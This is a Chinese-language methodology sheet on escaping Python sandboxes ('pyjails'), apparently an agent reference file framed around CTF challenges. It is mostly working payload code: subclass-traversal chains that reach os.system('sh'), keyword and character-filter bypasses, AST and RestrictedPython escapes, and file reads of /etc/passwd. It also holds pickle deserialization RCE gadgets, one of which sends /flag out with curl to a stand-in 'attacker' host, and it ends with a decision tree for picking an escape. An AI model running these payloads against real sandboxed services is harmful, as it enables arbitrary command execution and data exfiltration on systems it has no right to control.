# Python 沙箱逃逸（Pyjail）— 完整方法论

> **加载判据**：当需要完整的 pyjail 逃逸技术时加载本文档。
## 1. 通过子类遍历恢复 __builtins__

核心技术：遍历 Python 的类层级，找到有用的类。

### 调用链

```python
# 从任意对象字面量出发
().__class__  # <class 'tuple'>
().__class__.__bases__  # (<class 'object'>,)
().__class__.__bases__[0]  # <class 'object'>
().__class__.__bases__[0].__subclasses__()  # 所有已加载的类

# 寻找有用的子类（索引随 Python 版本变化）：
# 目标：os._wrap_close、warnings.catch_warnings、subprocess.Popen
# 示例：查找 os._wrap_close
for i, cls in enumerate("".__class__.__bases__[0].__subclasses__()):
    if "wrap_close" in str(cls):
        print(i, cls)
        break

# 经由 __init__.__globals__ 访问 os.system
().__class__.__bases__[0].__subclasses__()[INDEX].__init__.__globals__["system"]("sh")
```

### 常见有用子类

| 类 | 访问方式 | 用途 |
|---|---|---|
| `os._wrap_close` | `.__init__.__globals__['system']` | 命令执行 |
| `warnings.catch_warnings` | `.__init__.__globals__['__builtins__']['__import__']` | 恢复 `__import__` |
| `subprocess.Popen` | 直接：`Popen(['sh'], ...)` | 命令执行 |
| `importlib._bootstrap._ModuleLock` | `.__init__.__globals__` | 访问导入机制 |
| `codecs.IncrementalDecoder` | `.__init__.__globals__` | 另一个 globals 访问入口 |

### 其他起始对象

```python
"".__class__.__mro__[1].__subclasses__()  # 从字符串出发
[].__class__.__mro__[1].__subclasses__()  # 从列表出发
{}.__class__.__mro__[1].__subclasses__()  # 从字典出发
(0).__class__.__mro__[1].__subclasses__()  # 从整数出发
True.__class__.__mro__[1].__subclasses__()  # 从布尔值出发
```## 2. 关键字绕过技术

### 当 import/os/system 被过滤时

```python
# 字符串拼接
__builtins__.__dict__["__imp" + "ort__"]("o" + "s").system("sh")

# getattr
getattr(__builtins__, "__import__")("os").system("sh")
getattr(getattr(__builtins__, "__impo" + "rt__")("o" + "s"), "system")("sh")

# 用 chr() 构造
eval(chr(95) * 2 + chr(105) + chr(109) + chr(112) + chr(111) + chr(114) + chr(116) + chr(95) * 2)
# 构造出 "__import__"

# 字符串中的十六进制转义
eval("\x5f\x5f\x69\x6d\x70\x6f\x72\x74\x5f\x5f('os').system('sh')")

# Unicode 转义
eval("\u005f\u005f\u0069\u006d\u0070\u006f\u0072\u0074\u005f\u005f('os')")

# Base64
import base64

eval(base64.b64decode("X19pbXBvcnRfXygnb3MnKS5zeXN0ZW0oJ3NoJyk="))
```

### 当引号被过滤时

```python
# 用 chr() 在不用引号的情况下构造字符串
s = chr(115) + chr(104)  # "sh"
__import__(chr(111) + chr(115)).system(s)

# 使用 bytes/bytearray
eval(bytes([111, 115]).decode())  # "os"

# Python 2 中可用 input()（从 stdin 读取）
# 使用字典键：list({1:2})[0].__class__.__name__ 等
```

### 当点号被过滤时

```python
# 使用 getattr
getattr(getattr(__builtins__, "__import__")("os"), "system")("sh")

# 使用 __getattribute__
"".__class__.__getattribute__("".__class__, "__bases__")
```

### 当括号被过滤时

```python
# Python 2：print 是语句
# Python 3：装饰器、类定义或 __init_subclass__
@exec
@input
class X:
    pass

# 会提示输入，并把输入当作 Python 代码求值

# 使用 __init_subclass__
class Exploit:
    def __init_subclass__(cls, **kwargs):
        __import__("os").system("sh")

class Trigger(Exploit):
    pass
```## 3. 基于 AST 的沙箱绕过

某些沙箱会解析 AST 并屏蔽危险节点。

### 常见 AST 限制与绕过

| 被屏蔽的 AST 节点 | 绕过方式 |
|---|---|
| `ast.Import` / `ast.ImportFrom` | 改用 `__import__()` 调用 |
| `ast.Call` | 使用装饰器、`__init_subclass__` 或类实例化的副作用 |
| `ast.Attribute`（点号访问） | 使用 `getattr()` 或 `__getattribute__` |
| `ast.Subscript`（`[]`） | 使用 `__getitem__` 方法 |
| 所有表达式 | 使用格式化字符串：`f"{__import__('os').system('sh')}"` |

### 绕过调用限制

```python
# 若 ast.Call 被屏蔽但 ast.FunctionDef 被允许：
class X:
    __class_getitem__ = staticmethod(exec)

X['__import__("os").system("sh")']  # 下标操作触发 exec

# 或者通过 __init_subclass__
class Base:
    def __init_subclass__(cls, cmd="", **kwargs):
        __import__("os").system(cmd)

class Evil(Base, cmd="sh"):
    pass
```## 4. RESTRICTEDPYTHON 绕过

RestrictedPython 用于 Plone/Zope 以及部分 CTF。

### 关键限制与逃逸方式

| 限制 | 绕过方式 |
|---|---|
| 禁止 `_` 前缀属性 | 用计算出的字符串调用 `getattr` |
| 禁止 `__import__` | 遍历 `__subclasses__` 找到导入机制 |
| `_getattr_` 封装 | 找到不经过 `_getattr_` 的代码路径 |
| `_getiter_` 封装 | 用 `map`/`filter` 替代直接迭代 |

```python
# RestrictedPython 通常用 _getattr_ 来拦截属性访问
# 通过方法的 __func__ 访问 __globals__ 来绕过
[x for x in ().__class__.__bases__[0].__subclasses__() if "BuiltinImporter" in str(x)][
    0
].load_module("os").system("sh")
```## 5. 不使用 open() 读取文件

```python
# help() 函数会泄露文件内容
help.__class__.__init__.__globals__  # 访问 globals

# 交互模式下的 license() / credits()
# 它们内部使用 open()

# pathlib
from pathlib import Path

Path("/etc/passwd").read_text()

# os 模块
import os

os.read(os.open("/etc/passwd", os.O_RDONLY), 1000)

# codecs
import codecs

codecs.open("/etc/passwd").read()

# URL 处理器
import urllib.request

urllib.request.urlopen("file:///etc/passwd").read()

# linecache
import linecache

linecache.getlines("/etc/passwd")
```## 6. PICKLE 反序列化逃逸

若沙箱对不可信数据调用了 `pickle.loads()`：

```python
import pickle
import os

class Exploit(object):
    def __reduce__(self):
        return (os.system, ("sh",))

# 序列化
payload = pickle.dumps(Exploit())

# 原生 pickle 操作码（无需 Python 类）：
# cos\nsystem\n(S'sh'\ntR.
payload = b"cos\nsystem\n(S'sh'\ntR."
pickle.loads(payload)  # 执行 os.system('sh')
```

### 进阶 Pickle gadget

```python
# 多阶段：读取文件 + 通过网络发送
payload = b"""(S'curl http://attacker/?flag='
ios
system
(S'cat /flag | curl -d @- http://attacker/'
tR."""

# 在 pickle 中使用 __import__：
# c__builtin__\n__import__\n(S'os'\ntRp0\n(S'system'\ng0\ntR
```## 7. 代码对象操纵

构造 Python 代码对象，绕过对 `exec`/`eval` 的限制。

```python
import types

# 构造调用 os.system 的代码对象
code = types.CodeType(
    0,  # argcount
    0,  # posonlyargcount（Python 3.8+）
    0,  # kwonlyargcount
    2,  # nlocals
    4,  # stacksize
    0,  # flags
    b"\x97\x00...",  # 字节码（与平台相关）
    (None,),  # constants
    ("__import__", "os", "system", "sh"),  # names
    (),  # varnames
    "exploit",  # filename
    "exploit",  # name
    1,  # firstlineno
    b"",  # lnotab
)
exec(code)
```

### 更简单的做法：编译 + 修改

```python
# 编译被允许的代码，再修改字节码去做别的事
c = compile("pass", "<x>", "exec")
# 替换代码对象中的 co_code、co_consts、co_names
# 然后 exec(修改后的代码对象)
```## 8. PYTHON 2 与 PYTHON 3 的差异

| 方面 | Python 2 | Python 3 |
|---|---|---|
| `input()` | 对表达式求值（危险） | 读取字符串（安全） |
| `exec` | 语句：`exec "code"` | 函数：`exec("code")` |
| 字符串类型 | `str`（字节）+ `unicode` | `str`（Unicode）+ `bytes` |
| `file()` 内建 | 存在：`file('/etc/passwd').read()` | 已移除 |
| 除法 | 默认整除 | 浮点除法 |
| `__builtins__` | 模块或字典（视上下文而定） | 模块或字典 |
## 9. CTF PYJAIL 快速检查清单

```
1. 是哪个 Python 版本？（2 还是 3，具体小版本）
2. __builtins__ 里有哪些内容？
3. eval/exec 是否可用？
4. __import__ 是否可用？
5. 下划线（_）是否允许？
6. 点号（.）是否允许？
7. 括号是否允许？
8. 引号（' "）是否允许？
9. 是否有字符长度限制？
10. 是否允许换行？（多语句）
11. 输出是否会返回给你？
12. 哪些模块已被预先导入？
13. 该 jail 是 fork 模式还是线程模式？
14. 是否有 AST 层面的限制？
15. 是否有地方用到 pickle/marshal/shelve？
```## 10. 决策树

```
Python 沙箱逃逸
├── __builtins__ 完好？
│   ├── 是 → __import__('os').system('sh')
│   └── 否 → 需要恢复 builtins
├── 能访问 __class__/__bases__/__subclasses__？
│   ├── 是 → 遍历子类找到 os/subprocess
│   └── 否（下划线被屏蔽）
│       ├── getattr 可用？ → getattr((), chr(95)*2 + 'class' + chr(95)*2)
│       └── 全部被屏蔽？ → 尝试装饰器、f-string、代码对象
├── 关键字被过滤？
│   ├── 字符串拼接：'im'+'port'
│   ├── chr()：chr(105)+chr(109)+...
│   ├── 十六进制："\x69\x6d\x70\x6f\x72\x74"
│   └── getattr + 计算出的字符串
├── eval/exec 可用？
│   ├── 是 → 构造载荷字符串 + eval/exec
│   └── 否 → 类技巧（__init_subclass__、__class_getitem__）
├── 作用域内有 pickle/marshal？
│   └── 是 → 构造恶意 pickle → 通过 __reduce__ 调用 os.system
└── 只需要读取文件（无需 exec）？
    ├── pathlib.Path.read_text()
    ├── os.read(os.open(...))
    └── linecache.getlines()
```
